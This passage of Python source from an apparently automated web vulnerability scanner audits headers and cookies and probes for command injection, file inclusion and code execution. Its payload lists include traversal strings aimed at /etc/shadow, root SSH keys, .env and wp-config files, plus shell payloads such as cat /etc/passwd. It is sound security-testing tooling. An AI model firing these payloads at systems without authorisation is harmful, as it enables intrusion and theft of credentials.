                           "Neither X-Frame-Options nor CSP frame-ancestors is set, so the page can "
                           "be framed by an attacker site.",
                           "Send 'X-Frame-Options: DENY' and 'frame-ancestors none' in the CSP.")

        # Caching of sensitive pages.
        cache_control = r.headers.get("Cache-Control", "").lower()
        body_lower = r.text[:6000].lower() if r.text else ""
        looks_sensitive = ("type=\"password\"" in body_lower or "type='password'" in body_lower
                           or "csrf" in body_lower or "login" in body_lower)
        if looks_sensitive and not any(t in cache_control for t in ("no-store", "no-cache", "private")):
            output += "  [!] Page looks authentication-related but is cacheable\n"
            self._add_vuln("Sensitive Page Cacheable", "medium", url,
                           f"Response for an authentication page has Cache-Control: '{cache_control or 'unset'}'.",
                           "Send 'Cache-Control: no-store' on pages that render credentials, tokens or PII.")

        # Information disclosure through banners.
        for header in ("Server", "X-Powered-By", "X-AspNet-Version", "X-AspNetMvc-Version",
                       "X-Runtime", "X-Generator", "X-Drupal-Cache", "X-Varnish", "Via",
                       "X-Backend-Server", "X-Served-By"):
            value = r.headers.get(header, "")
            if value:
                output += f"  [i] {header:38s} leaks: {value[:80]}\n"
                self._add_vuln(f"{header} Banner Disclosure", "info", url,
                               f"'{header}: {value}' exposes implementation details.",
                               f"Remove or neutralise the {header} header to reduce fingerprinting.")

        if r.headers.get("X-XSS-Protection"):
            output += "  [i] X-XSS-Protection is deprecated (removed from modern browsers)\n"

        output += f"\n[i] {missing_count} recommended header(s) missing.\n"
        return ToolResult(ok=True, output=output,
                          metadata={"headers_analyzed": True, "missing": missing_count})

    def _check_header_value(self, header: str, value: str, url: str, https: bool, output: str) -> None:
        """Validate that a present header actually carries a strong policy."""
        if header == "Strict-Transport-Security":
            m = re.search(r"max-age=(\d+)", value, re.IGNORECASE)
            if not m:
                output += "      [!] HSTS without max-age\n"
                self._add_vuln("Malformed HSTS", "low", url, f"HSTS value '{value}' has no max-age.",
                               "Set 'max-age=31536000; includeSubDomains; preload'.")
            elif int(m.group(1)) < 15552000:
                output += f"      [!] HSTS max-age {m.group(1)} is below 180 days\n"
                self._add_vuln("Weak HSTS max-age", "low", url,
                               f"HSTS max-age={m.group(1)} is shorter than the 15552000s minimum.",
                               "Raise max-age to at least 15552000 (180 days), ideally 31536000.")
            if "includesubdomains" not in value.lower():
                output += "      [!] HSTS missing includeSubDomains\n"
                self._add_vuln("HSTS Missing includeSubDomains", "low", url,
                               f"HSTS value '{value}' does not include includeSubDomains.",
                               "Add includeSubDomains so subdomains are covered.")
            if not https:
                output += "      [i] HSTS over plain HTTP is ignored by browsers\n"
        elif header == "Content-Security-Policy":
            lowered = value.lower()
            if "default-src" not in lowered and "script-src" not in lowered:
                output += "      [!] CSP has neither default-src nor script-src\n"
                self._add_vuln("CSP Without default-src/script-src", "low", url,
                               f"CSP '{value[:120]}' defines no default-src or script-src fallback.",
                               "Start the policy with 'default-src 'self''.")
            if "unsafe-inline" in lowered:
                output += "      [!] CSP allows unsafe-inline\n"
                self._add_vuln("CSP Allows unsafe-inline", "medium", url,
                               f"CSP contains 'unsafe-inline': {value[:120]}",
                               "Remove unsafe-inline; move inline code to files or use nonces/hashes.")
            if "unsafe-eval" in lowered:
                output += "      [!] CSP allows unsafe-eval\n"
                self._add_vuln("CSP Allows unsafe-eval", "medium", url,
                               f"CSP contains 'unsafe-eval': {value[:120]}",
                               "Remove unsafe-eval; refactor code that relies on eval/new Function.")
            if re.search(r"(?:default-src|script-src|connect-src|frame-src|img-src)[^;]*\*", lowered):
                output += "      [!] CSP contains a wildcard source\n"
                self._add_vuln("CSP Wildcard Source", "medium", url,
                               f"CSP uses a wildcard source: {value[:120]}",
                               "Replace wildcards with explicit trusted origins.")
            if "frame-ancestors" not in lowered:
                output += "      [i] CSP has no frame-ancestors directive\n"
            if "object-src" not in lowered:
                output += "      [i] CSP has no object-src (legacy plugin injection)\n"
        elif header == "X-Content-Type-Options":
            if value.strip().lower() != "nosniff":
                output += f"      [!] X-Content-Type-Options should be exactly 'nosniff', got '{value}'\n"
                self._add_vuln("Invalid X-Content-Type-Options", "low", url,
                               f"X-Content-Type-Options is '{value}', not 'nosniff'.",
                               "Send 'X-Content-Type-Options: nosniff'.")
        elif header == "Referrer-Policy":
            weak = {"unsafe-url", "no-referrer-when-downgrade", "origin-when-cross-origin", ""}
            if value.strip().lower() in weak:
                output += f"      [!] Weak Referrer-Policy: {value}\n"
                self._add_vuln("Weak Referrer-Policy", "low", url,
                               f"Referrer-Policy is '{value}', which can leak URLs to third parties.",
                               "Use 'strict-origin-when-cross-origin' or stricter.")
        elif header == "Permissions-Policy":
            if "*" in value:
                output += "      [!] Permissions-Policy grants a feature to all origins\n"
                self._add_vuln("Permissive Permissions-Policy", "low", url,
                               f"Permissions-Policy contains a wildcard: {value[:120]}",
                               "Grant browser features only to your own origin.")

    # ---- Cookie Security ----

    async def _cookie_analyze(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"Cookie security analysis: {url}\n\n"
        try:
            r = await self.client.get(url, timeout=10)
        except Exception as exc:
            return ToolResult(ok=False, output=f"Error fetching {url}: {_err_text(exc)}", metadata={})
        raw_cookies = r.headers.get_list("set-cookie")
        if not raw_cookies:
            output += "[-] No Set-Cookie headers returned by this endpoint.\n"
            return ToolResult(ok=True, output=output, metadata={"cookies_analyzed": True, "count": 0})

        https = url.lower().startswith("https://")
        issue_count = 0
        for raw in raw_cookies:
            name, value, attrs = self._parse_cookie(raw)
            secure = "secure" in attrs
            httponly = "httponly" in attrs
            samesite = attrs.get("samesite", "")
            persistent = "expires" in attrs or "max-age" in attrs
            sensitive = bool(re.search(r"(?i)(sess|sid|auth|token|jwt|csrf|xsrf|login|remember|admin)", name))

            output += f"  [{name}]\n"
            output += f"    value    : {value[:40]}{'...' if len(value) > 40 else ''}\n"
            output += f"    flags    : Secure={'yes' if secure else 'NO'} " \
                      f"HttpOnly={'yes' if httponly else 'NO'} " \
                      f"SameSite={samesite or 'unset'} " \
                      f"scope={attrs.get('domain', '-')}{attrs.get('path', '')}\n"
            if re.match(r"^eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.", value):
                output += "    [i] value looks like a JWT — inspect claims for sensitive data\n"

            problems: list[tuple[str, str, str, str]] = []   # (title, severity, evidence, fix)
            if not httponly:
                problems.append((
                    f"Cookie '{name}' Missing HttpOnly",
                    "medium" if sensitive else "low",
                    f"Set-Cookie for '{name}' has no HttpOnly attribute.",
                    "Add HttpOnly so client-side script cannot read the cookie."))
            if not secure:
                problems.append((
                    f"Cookie '{name}' Missing Secure",
                    "medium" if sensitive else "low",
                    f"Set-Cookie for '{name}' has no Secure attribute"
                    + ("" if https else " (endpoint served over http — Secure cannot be honoured)") + ".",
                    "Add Secure so the cookie is only sent over HTTPS."))
            if not samesite:
                problems.append((
                    f"Cookie '{name}' Missing SameSite",
                    "low" if not sensitive else "medium",
                    f"Set-Cookie for '{name}' has no SameSite attribute; browsers default to Lax but "
                    "cross-site requests may still carry it.",
                    "Set SameSite=Lax or SameSite=Strict."))
            elif samesite.lower() == "none" and not secure:
                problems.append((
                    f"Cookie '{name}' SameSite=None Without Secure",
                    "medium",
                    f"'{name}' declares SameSite=None without Secure, which browsers reject and which "
                    "would otherwise expose it to every cross-site request.",
                    "Always pair SameSite=None with Secure."))
            if sensitive and persistent:
                problems.append((
                    f"Cookie '{name}' Is Persistent Session Cookie",
                    "low",
                    f"Session-like cookie '{name}' sets Expires/Max-Age ({attrs.get('expires') or attrs.get('max-age')}), "
                    "so it outlives the browser session.",
                    "Use session cookies (no Expires/Max-Age) for authentication state."))
            domain = attrs.get("domain", "")
            if domain.startswith("."):
                problems.append((
                    f"Cookie '{name}' Overly Broad Domain",
                    "low",
                    f"'{name}' is scoped to '{domain}', sharing it with every subdomain.",
                    "Scope the cookie to the exact host that needs it."))
            if name.startswith("__Host-") and (domain or attrs.get("path") != "/" or not secure):
                problems.append((
                    f"Cookie '{name}' Violates __Host- Prefix Rules",
                    "low",
                    f"'{name}' uses the __Host- prefix but sets Domain, a non-'/' Path, or lacks Secure.",
                    "A __Host- cookie must have no Domain, Path=/ and the Secure attribute."))
            if name.startswith("__Secure-") and not secure:
                problems.append((
                    f"Cookie '{name}' Violates __Secure- Prefix Rules",
                    "low",
                    f"'{name}' uses the __Secure- prefix without the Secure attribute.",
                    "Add Secure to any __Secure- prefixed cookie."))

            for title, severity, evidence, fix in problems:
                issue_count += 1
                output += f"    [!] {title}: {evidence}\n"
                self._add_vuln(title, severity, url, evidence, fix)
            if not problems:
                output += "    [+] No attribute issues found\n"

        output += f"\n[i] {len(raw_cookies)} cookie(s) inspected, {issue_count} issue(s) recorded.\n"
        return ToolResult(ok=True, output=output,
                          metadata={"cookies_analyzed": True, "count": len(raw_cookies),
                                    "issues": issue_count})

    def _parse_cookie(self, raw: str) -> tuple[str, str, dict[str, str]]:
        """Split a Set-Cookie header into (name, value, {attr: value})."""
        parts = [p.strip() for p in raw.split(";") if p.strip()]
        name, _, value = parts[0].partition("=")
        attrs: dict[str, str] = {}
        for part in parts[1:]:
            key, _, val = part.partition("=")
            attrs[key.strip().lower()] = val.strip()
        return name.strip(), value.strip(), attrs

    # ---- Blind (time-based) execution probe ----

    async def _timing_probe(self, url: str, params: dict[str, str], expected_delay: float,
                            method: str = "GET", repeats: int = 2,
                            benign: str = "1") -> tuple[bool, float, float]:
        """Prove blind execution with a delay payload.

        Caches the benign baseline (median of 2 requests) per (url, method, param)
        so testing multiple payloads on the same parameter avoids redundant baseline
        round-trips.
        """
        import statistics
        if not params:
            return False, 0.0, 0.0
        key = next(iter(params))

        async def once(value: str) -> float:
            query = dict(params)
            query[key] = value
            start = time.monotonic()
            try:
                if method == "POST":
                    await self.client.post(url, data=query, timeout=expected_delay + 12)
                else:
                    await self.client.get(url, params=query, timeout=expected_delay + 12)
            except Exception:
                pass
            return (time.monotonic() - start) * 1000

        cache_key = (url, method, key)
        baseline = self._timing_baselines.get(cache_key)
        if baseline is None:
            samples: list[float] = []
            for _ in range(2):
                try:
                    samples.append(await once(benign))
                except Exception:
                    samples.append(0.0)
            baseline = statistics.median(samples) if samples else 0.0
            self._timing_baselines[cache_key] = baseline
        threshold = max(baseline + expected_delay * 800, 2000.0)
        observed: list[float] = []
        for _ in range(repeats):
            try:
                observed.append(await once(params[key]))
            except Exception:
                observed.append(0.0)
        best = max(observed) if observed else 0.0
        confirmed = bool(observed) and all(o >= threshold for o in observed) and best >= 2000
        return confirmed, baseline, best

    def _resolve_param(self, action: Action, url: str, preferred: list[str]) -> tuple[str | None, bool]:
        """Pick the parameter to inject. Returns (name, came_from_url)."""
        if action.param_name:
            return action.param_name, True
        if "?" in url:
            for pair in url.split("?", 1)[1].split("&"):
                if "=" in pair:
                    return pair.split("=", 1)[0], True
        return None, False

    # ---- OS Command Injection ----

    async def _command_injection_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"Command injection test: {url}\n\n"
        method = action.method if action.method in ("GET", "POST") else "GET"

        param, known = self._resolve_param(
            action, url, ["cmd", "command", "exec", "ip", "host", "ping", "domain", "url", "q"])
        names = [param] if known else ["cmd", "command", "exec", "ip", "host", "ping", "domain", "url", "q"]
        if not known:
            output += "[i] No parameter supplied — probing common command-bearing names.\n"

        # Arithmetic oracle: a shell has to *compute* the value, so a verbatim
        # reflection of the payload can never produce it.
        a = random.randint(211, 989)
        b = random.randint(1013, 9973)
        product = str(a * b)
        expr = f"{a}*{b}"
        token = f"cfcmd{random.randint(10000, 99999)}"
        b64 = base64.b64encode(f"{token}".encode()).decode()

        payloads: list[tuple[str, str, str]] = [
            (f";echo $(({expr}));", "sh semicolon arithmetic", product),
            (f"|echo $(({expr}))", "sh pipe arithmetic", product),
            (f"&&echo $(({expr}))", "sh AND arithmetic", product),
            (f"&echo $(({expr}))", "sh background arithmetic", product),
            (f"`echo $(({expr}))`", "backtick substitution", product),
            (f"$(echo $(({expr})))", "$() substitution", product),
            (f"\necho $(({expr}))\n", "newline separated", product),
            (f"|expr {a} \\* {b}", "expr(1) arithmetic", product),
            (f"'echo $(({expr}))'", "single-quote wrapped", product),
            (f'";echo $(({expr}));"', "double-quote wrapped", product),
            (f";echo {b64} | base64 -d;", "GNU base64 decode", token),
            (f";echo {b64} | base64 -D;", "BSD base64 decode", token),
            (f";python3 -c 'print({a}*{b})';", "python3 -c", product),
            (f";php -r 'echo {a}*{b};';", "php -r", product),
            (f";node -e 'console.log({a}*{b})';", "node -e", product),
            (f";perl -e 'print {a}*{b}';", "perl -e", product),
            (f";ruby -e 'print {a}*{b}';", "ruby -e", product),
            (";id;", "id(1)", "uid="),
            ("|id", "id pipe", "uid="),
            ("&&id", "id AND", "uid="),
            (";cat /etc/passwd;", "cat /etc/passwd", "root:x:0:0"),
            ("|cat /etc/passwd", "cat pipe", "root:x:0:0"),
            ("&type C:\\windows\\win.ini&", "windows type", "[fonts]"),
            ("|type C:\\windows\\win.ini", "windows type pipe", "[fonts]"),
            (f"&powershell -c {a}*{b}", "powershell arithmetic", product),
        ]
        blind: list[tuple[str, str, float]] = [
            (";sleep 5;", "sh sleep 5", 5),
            ("|sleep 5", "sh pipe sleep", 5),
            ("&&sleep 5", "sh AND sleep", 5),
            ("$(sleep 5)", "$() sleep", 5),
            ("`sleep 5`", "backtick sleep", 5),
            (";ping -c 5 127.0.0.1;", "ping -c 5", 4),
            ("&ping -n 5 127.0.0.1&", "windows ping -n 5", 4),
            ("&timeout /t 5", "windows timeout", 5),
            (";perl -e 'sleep 5';", "perl sleep", 5),
            (";python3 -c 'import time;time.sleep(5)';", "python sleep", 5),
        ]

        found = False

        async def _probe_ci(name: str, payload: str, label: str, proof: str):
            try:
                if method == "POST":
                    r = await self.client.post(url, data={name: payload}, timeout=12)
                else:
                    r = await self.client.get(url, params={name: payload}, timeout=12)
                return name, payload, label, proof, r, None
            except Exception as exc:
                return name, payload, label, proof, None, exc

        for name in names:
            probed = await self._bounded_gather(
                [_probe_ci(name, payload, label, proof) for payload, label, proof in payloads],
                concurrency=10,
            )
            for _, payload, label, proof, r, exc in probed:
                if exc is not None:
                    output += f"  [-] {name} / {label}: {_err_text(exc)}\n"
                    continue
                body = r.text[:12000]
                if proof in body:
                    output += (f"[!] Command injection confirmed — param '{name}' via {label}: "
                               f"server returned '{proof}'\n")
                    self._add_vuln(
                        f"OS Command Injection — {name}",
                        "critical", url,
                        f"Payload '{payload}' ({label}) on parameter '{name}' ({method}) caused the "
                        f"server to execute a command; response contained '{proof}'.",
                        "Never pass user input to a shell. Invoke external programs through APIs that "
                        "take argument arrays (e.g. subprocess without shell=True) and validate input "
                        "against a strict allowlist.",
                    )
                    found = True
                    break
            if found:
                break

        if not found:
            output += "[i] Output-based injection not confirmed. Running blind (time-based) probes...\n"
            for name in names:
                base_query = {name: "1"}
                for payload, label, delay in blind:
                    probe_query = {name: payload}
                    confirmed, baseline, observed = await self._timing_probe(
                        url, probe_query, delay, method=method)
                    output += (f"    {label}: baseline {baseline:.0f}ms -> {observed:.0f}ms "
                               f"{'[!] DELAY' if confirmed else '[.] no delay'}\n")
                    if confirmed:
                        output += (f"[!] Blind command injection likely — param '{name}' via {label}: "
                                   f"{observed/1000:.1f}s vs baseline {baseline/1000:.1f}s\n")
                        self._add_vuln(
                            f"Blind OS Command Injection — {name}",
                            "critical", url,
                            f"Payload '{payload}' ({label}) delayed the response to {observed:.0f}ms "
                            f"against a {baseline:.0f}ms baseline, consistent with shell execution.",
                            "Never pass user input to a shell. Use argument-array APIs and strict "
                            "input validation.",
                        )
                        found = True
                        break
                if found:
                    break

        if not found:
            output += "[-] No command injection detected via output or blind probes.\n"
        return ToolResult(ok=True, output=output, metadata={"ci_tested": True, "found": found})

    # ---- Local File Inclusion ----

    async def _lfi_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        method = action.method if action.method in ("GET", "POST") else "GET"
        param, known = self._resolve_param(
            action, url, ["file", "filename", "path", "page", "template", "view", "doc",
                          "include", "dir", "folder", "cat", "show", "load", "read"])
        names = [param] if known else ["file", "path", "page", "template", "view",
                                       "include", "doc", "load"]
        output = f"LFI test: {url}\n\n"
        if not known:
            output += "[i] No parameter supplied — probing common file-bearing parameter names.\n"

        token = f"cflfi{random.randint(10000, 99999)}"
        # (payload, label) — detection is signature driven, not payload driven, so
        # encoded and wrapper variants are all covered by the same rules.
        payloads: list[tuple[str, str]] = [
            ("../../../etc/passwd", "classic unix traversal"),
            ("../../../../../../../../etc/passwd", "deep unix traversal"),
            ("....//....//....//etc/passwd", "filter-bypass dots"),
            ("..%2F..%2F..%2Fetc%2Fpasswd", "url-encoded unix"),
            ("..%252F..%252F..%252Fetc%252Fpasswd", "double-encoded unix"),
            ("..%c0%af..%c0%af..%c0%afetc/passwd", "overlong UTF-8 unix"),
            ("..;/..;/..;/etc/passwd", "semicolon traversal"),
            ("..\\..\\..\\etc\\passwd", "backslash unix"),
            ("/etc/passwd", "absolute unix"),
            ("/etc/passwd%00", "null-byte truncate (unix)"),
            ("../../../etc/passwd%00.jpg", "null-byte extension bypass"),
            ("/etc/shadow", "shadow file"),
            ("/etc/hosts", "hosts file"),
            ("/proc/self/environ", "process environment"),
            ("/proc/self/cmdline", "process cmdline"),
            ("/root/.ssh/id_rsa", "root SSH key"),
            ("/home/" + (urlparse(self.target).hostname or "www") + "/.bash_history", "shell history"),
            ("~/.bash_history", "home history"),
            ("/var/log/apache2/access.log", "apache access log"),
            ("/var/log/nginx/access.log", "nginx access log"),
            ("../.env", "dotenv"),
            ("../../.env", "dotenv (up 2)"),
            ("../.git/config", "git config"),
            ("../wp-config.php", "wp-config.php"),
            ("..\\..\\..\\windows\\win.ini", "classic windows traversal"),
            ("..\\..\\..\\..\\..\\windows\\win.ini", "deep windows traversal"),
            ("..%5C..%5C..%5Cwindows%5Cwin.ini", "url-encoded windows"),
            ("..%255C..%255C..%255Cwindows%255Cwin.ini", "double-encoded windows"),
            ("C:\\windows\\win.ini", "absolute windows"),
            ("C:\\windows\\system32\\drivers\\etc\\hosts", "windows hosts"),
            ("C:\\windows\\win.ini%00.png", "windows null byte"),
            ("\\\\windows\\win.ini", "UNC path"),
            # --- PHP stream wrappers ---
            ("php://filter/convert.base64-encode/resource=index.php", "php filter -> index.php"),
            ("php://filter/convert.base64-encode/resource=../config.php", "php filter -> config.php"),
            ("php://filter/convert.base64-encode/resource=../../../etc/passwd", "php filter -> passwd"),
            ("php://filter/resource=index.php", "php filter raw"),
            ("php://input", "php input stream"),
            ("file:///etc/passwd", "file:// wrapper"),
            ("data://text/plain;base64,PGgyPmxmaTwvaDI+", "data:// wrapper"),
            ("expect://id", "expect:// wrapper"),
            ("zip://../uploads/shell.zip%23shell.php", "zip:// wrapper"),
            ("phar://./uploads/avatar.phar/.txt", "phar:// wrapper"),
            ("/etc/passwd\x00", "raw null byte"),
            (f"/tmp/{token}.lfi", "probe tmp write"),
        ]

        findings: list[dict[str, str]] = []
        baseline_hash = ""
        try:
            base_q = {names[0]: "index"}
            if method == "POST":
                baseline_resp = await self.client.post(url, data=base_q, timeout=10)
            else:
                baseline_resp = await self.client.get(url, params=base_q, timeout=10)
            baseline_hash = hashlib.md5(baseline_resp.text[:8000].encode()).hexdigest()
        except Exception:
            pass

        async def _probe_lfi(name: str, payload: str, label: str):
            try:
                if method == "POST":
                    r = await self.client.post(url, data={name: payload}, timeout=10)
                else:
                    r = await self.client.get(url, params={name: payload}, timeout=10)
                return name, payload, label, r, None
            except Exception as exc:
                return name, payload, label, None, exc

        for name in names:
            probed = await self._bounded_gather(
                [_probe_lfi(name, payload, label) for payload, label in payloads],
                concurrency=12,
            )
            for _, payload, label, r, exc in probed:
                if exc is not None:
                    output += f"  [-] {name} / {label}: {_err_text(exc)}\n"
                    continue
                body = r.text[:12000]
                hit = self._lfi_detect(body, token)
                if not hit:
                    continue
                if hashlib.md5(body[:8000].encode()).hexdigest() == baseline_hash and hit["severity"] != "critical":
                    continue
                output += (f"[!] LFI confirmed — param '{name}' via {label}: '{payload}' disclosed "
                           f"{hit['label']}\n")
                snippet = hit["snippet"].replace("\n", " ")[:120]
                output += f"    proof: {snippet}\n"
                self._add_vuln(
                    f"Local File Inclusion — {name}",
                    hit["severity"], url,
                    f"Payload '{payload}' ({label}) on parameter '{name}' ({method}) returned local "
                    f"file content ({hit['label']}): {snippet}",
                    "Resolve user-supplied paths against a fixed base directory and an allowlist of "
                    "known files. Reject traversal sequences, null bytes and stream wrappers "
                    "(php://, data://, expect://), and disable remote/file wrappers.",
                )
                findings.append({"param": name, "payload": payload, "label": hit["label"]})
                flags = self._check_for_flags(body, response_headers(r), str(r.url))
                if flags:
                    output += f"    [!] FLAG in disclosed file: {', '.join(flags[:3])}\n"
                break
            if findings:
                break

        if not findings:
            output += "[-] No LFI detected across traversal, encoding and stream-wrapper payloads.\n"
        return ToolResult(ok=True, output=output,
                          metadata={"lfi_tested": True, "found": bool(findings),
                                    "findings": findings})

    def _lfi_detect(self, body: str, token: str) -> dict[str, str] | None:
        """Signature-based detection of disclosed local file content."""
        b64_blob = LFI_B64_RE.search(body)
        if b64_blob:
            try:
                decoded = base64.b64decode(b64_blob.group(0) + "==", validate=False).decode(
                    "utf-8", errors="ignore")
                for pattern, sev, label in LFI_CRITICAL_RULES + LFI_HIGH_RULES:
                    if pattern.search(decoded):
                        return {"severity": sev, "label": f"php://filter base64 -> {label}",
                                "snippet": decoded[:200]}
            except Exception:
                pass
        for rules in (LFI_CRITICAL_RULES, LFI_HIGH_RULES):
            for pattern, sev, label in rules:
                m = pattern.search(body)
                if m:
                    return {"severity": sev, "label": label, "snippet": m.group(0)}
        if token in body and "root:" in body:
            return {"severity": "high", "label": "tmp write probe", "snippet": token}
        return None

    # ---- Remote Code Execution ----

    async def _rce_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        method = action.method if action.method in ("GET", "POST") else "GET"
        param, known = self._resolve_param(
            action, url, ["cmd", "command", "exec", "code", "eval", "q", "input", "payload"])
        names = [param] if known else ["cmd", "command", "exec", "code", "eval", "q", "input"]
        output = f"RCE test: {url} (param: {param or 'auto-probe'})\n\n"
        if not known:
            output += "[i] No parameter supplied — probing common code-execution parameter names.\n"

        # Arithmetic oracle: the payload only contains the *expression*, so the
        # product can only appear if something actually evaluated it.
        a = random.randint(311, 989)
        b = random.randint(1019, 9973)
        product = str(a * b)
        expr = f"{a}*{b}"

        payloads: list[tuple[str, str, str]] = [
            # --- shell / process execution ---
            (f";echo $(({expr}));", "sh arithmetic echo", product),
            (f"|echo $(({expr}))", "sh pipe arithmetic", product),
            (f"&&echo $(({expr}))", "sh AND arithmetic", product),
            (f"`echo $(({expr}))`", "backtick substitution", product),
            (f"$(echo $(({expr})))", "$() substitution", product),
            (f"\necho $(({expr}))\n", "newline arithmetic", product),
            (f"system('echo $(({expr}))');", "PHP system()", product),
            (f"passthru('echo $(({expr}))');", "PHP passthru()", product),
            (f"shell_exec('echo $(({expr}))');", "PHP shell_exec()", product),
            (f"os.system('echo $(({expr}))')", "Python os.system", product),
            (f"__import__('os').popen('echo $(({expr}))').read()", "Python popen", product),
            (f"require('child_process').execSync('echo $(({expr}))').toString()", "Node execSync", product),
            (f"Runtime.getRuntime().exec(new String[]{{\"sh\",\"-c\",\"echo $(({expr}))\"}})", "Java exec", product),
            # --- template / expression evaluation (SSTI -> RCE) ---
            (f"{{{{{expr}}}}}", "Jinja2/Twig expression", product),
            (f"${{{expr}}}", "FreeMarker/EL expression", product),
            (f"<%= {expr} %>", "ERB expression", product),
            (f"#{{{expr}}}", "Ruby interpolation", product),
            (f"${{T(java.lang.Math).abs({expr})}}", "SpEL expression", product),
            (f"{{{{{expr}|safe}}}}", "Jinja2 filtered expression", product),
            # --- generic eval sinks ---
            (f"eval({expr})", "generic eval()", product),
            (f"assert({expr})", "Python assert-eval", product),
            # --- well-known fingerprints ---
            ("phpinfo();", "PHP phpinfo()", "PHP Version"),
            (f";cat /etc/passwd;", "cat /etc/passwd", "root:x:0:0"),
            ("|type C:\\windows\\win.ini", "windows type", "[fonts]"),
        ]
        blind: list[tuple[str, str, float]] = [
            (";sleep 5;", "sh sleep 5", 5),
            ("|sleep 5", "sh pipe sleep", 5),
            ("&&sleep 5", "sh AND sleep", 5),
            ("$(sleep 5)", "$() sleep", 5),
            ("`sleep 5`", "backtick sleep", 5),
            (";ping -c 5 127.0.0.1;", "ping -c 5", 4),
            ("&ping -n 5 127.0.0.1&", "windows ping", 4),
            ("&timeout /t 5", "windows timeout", 5),
            ("Start-Sleep -Seconds 5", "powershell sleep", 5),
            ("time.sleep(5)", "python sleep", 5),
            ("Thread.sleep(5000)", "java sleep", 5),
            ("{{''.__class__.__mro__[1].__subclasses__()}}", "Jinja2 sandbox probe", 0),
        ]

        found = False

        async def _probe_rce(name: str, payload: str, label: str, proof: str):
            try:
                if method == "POST":
                    r = await self.client.post(url, data={name: payload}, timeout=12)
                else:
                    r = await self.client.get(url, params={name: payload}, timeout=12)
                return name, payload, label, proof, r, None
            except Exception as exc:
                return name, payload, label, proof, None, exc

        for name in names:
            probed = await self._bounded_gather(
                [_probe_rce(name, payload, label, proof) for payload, label, proof in payloads],
                concurrency=10,
            )
            for _, payload, label, proof, r, exc in probed:
                if exc is not None:
                    output += f"  [-] {name} / {label}: {_err_text(exc)}\n"
                    continue
                body = r.text[:12000]
                if proof and proof in body and proof != expr:
                    output += (f"[!] RCE confirmed — param '{name}' via {label}: server evaluated the "
                               f"expression and returned '{proof}'\n")
                    self._add_vuln(
                        f"Remote Code Execution — {name}",
                        "critical", url,
                        f"Payload '{payload}' ({label}) on parameter '{name}' ({method}) was evaluated "
                        f"server-side; the computed value '{proof}' appeared in the response.",
                        "Never pass user input to eval/exec/system/template rendering. Use allowlisted "
                        "server-side operations, sandboxed templating, and strict input validation.",
                    )
                    found = True
                    break
            if found:
                break

        if not found:
            output += "[i] Output-based RCE not confirmed. Running blind (time-based) probes...\n"
            for name in names:
                for payload, label, delay in blind:
                    if delay <= 0:
                        continue
                    confirmed, baseline, observed = await self._timing_probe(
                        url, {name: payload}, delay, method=method)
                    output += (f"    {label}: baseline {baseline:.0f}ms -> {observed:.0f}ms "
                               f"{'[!] DELAY' if confirmed else '[.] no delay'}\n")
                    if confirmed:
                        output += (f"[!] Blind RCE likely — param '{name}' via {label}: "
                                   f"{observed/1000:.1f}s vs baseline {baseline/1000:.1f}s\n")
                        self._add_vuln(
                            f"Blind RCE (time-based) — {name}",
                            "critical", url,
                            f"Payload '{payload}' ({label}) delayed the response to {observed:.0f}ms "
                            f"against a {baseline:.0f}ms baseline, indicating server-side execution.",
                            "Never pass user input to a shell or eval. Use allowlisted server-side "
                            "operations and strict input validation.",
                        )
                        found = True
                        break
                if found:
                    break

        if not found:
            output += "[-] No RCE detected via output or blind probes.\n"
        return ToolResult(ok=True, output=output, metadata={"rce_tested": True, "found": found})

    async def _subdomain_guess(self, action: Action) -> ToolResult:
        import socket as _sock
        parsed = urlparse(self.target)
        domain = parsed.hostname or "example.com"
        parts = domain.split(".")
        if len(parts) > 2:
            domain = ".".join(parts[-2:])
        output = f"Subdomain enumeration for {domain}\n\n"
        subs = [
            "www","mail","ftp","admin","api","dev","test","staging","blog","shop",
            "forum","vpn","git","jenkins","jira","confluence","wiki","docs","cdn",
            "assets","static","img","media","portal","app","apps","beta","alpha",
            "demo","sandbox","internal","intranet","oa","crm","erp","hr","finance",
            "backup","db","mysql","redis","elastic","grafana","prometheus","kibana",
            "swagger","health","status","m","mobile","ws","socket","stream","v1","v2",
        ]
        resolved = []
        try:
            from ccode.integrations import run_subfinder, available_tools
            ext = available_tools()
            if ext.get("subfinder"):
                output += "[i] subfinder detected — running passive enumeration...\n"
                try:
                    sf_result = await run_subfinder(domain)
                    if sf_result.subdomains:
                        for s in sf_result.subdomains:
                            output += f"  [+] {s}\n"
                            resolved.append(s)
                    if sf_result.errors:
                        output += f"  [!] subfinder: {', '.join(sf_result.errors)}\n"
                except Exception as e:
                    output += f"  [!] subfinder error: {e}\n"
        except Exception:
            pass
        output += "[i] Falling back to built-in candidate resolution...\n"
        loop = asyncio.get_running_loop()

        async def _resolve_sub(s: str) -> tuple[str, str] | None:
            candidate = f"{s}.{domain}"
            try:
                infos = await asyncio.wait_for(loop.getaddrinfo(candidate, None), timeout=2.0)
                if infos:
                    addr = infos[0][4][0]
                    return candidate, str(addr)
            except Exception:
                return None
            return None

        dns_results = await self._bounded_gather([_resolve_sub(s) for s in subs], concurrency=20)
        for item in dns_results:
            if item is not None:
                candidate, addr = item
                output += f"  [+] {candidate:35s} -> {addr}\n"
                resolved.append(candidate)
        if not resolved:
            output += "[-] No subdomains resolved.\n"
        else:
            self._add_vuln(
                f"Subdomain Discovery ({len(resolved)})",
                "info",
                domain,
                f"Resolved subdomains: {', '.join(resolved[:10])}{' ...' if len(resolved)>10 else ''}",
                "Ensure subdomains are inventoried and hardened; decommission unused ones.",
            )
        return ToolResult(ok=True, output=output, metadata={"subdomains": resolved, "count": len(resolved)})

    # ---- Parameter Discovery (New) ----

    async def _discover_params(self, action: Action) -> ToolResult:
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        r = await self.client.get(url, timeout=15)
        html = r.text[:30000]
        params = parse_html_params(html, url)
        js_params = parse_json_params(html)
        all_params = params + js_params
        self._discovered_params = all_params

        output = f"Parameter discovery on {url}\n\n"
